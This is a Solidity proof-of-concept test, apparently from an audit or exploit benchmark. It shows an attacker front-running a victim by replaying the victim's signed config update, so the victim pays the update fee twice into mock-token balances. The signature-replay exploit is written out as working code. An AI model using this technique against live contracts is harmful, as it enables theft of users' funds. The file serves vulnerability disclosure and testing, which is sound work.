// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        address signer = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 cost = 100e18;

        // Normal deployment configuration.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);

        // Victim funds and approves the protocol for payment.
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates an agent with a signed request, becoming deployment owner.
        string memory proposal = "proposal";
        string memory serverURL = "server";
        (bytes memory createSig, ) = generateSignature(projectId, proposal, serverURL);

        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, workerAddress, serverURL, address(mockToken), createSig
        );

        // Victim signs an update-config message.
        string memory updatedConfig = "updated-config";
        (bytes memory updateSig, ) = generateSignature(projectId, updatedConfig, "app.crestal.network");

        uint256 victimBefore = mockToken.balanceOf(signer);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Attacker front-runs with the victim's signature.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, updateSig
        );

        // Victim's own transaction also executes with the same signature.
        vm.prank(signer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, updateSig
        );

        uint256 victimLoss = victimBefore - mockToken.balanceOf(signer);
        uint256 feeGain = mockToken.balanceOf(feeWallet) - feeBefore;

        assertEq(victimLoss, 2 * cost, "victim double charged");
        assertEq(feeGain, 2 * cost, "fee wallet double charged");

        _impact("victim_loss", victimLoss);
        _impact("funds_at_risk", cost);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);
    }
}
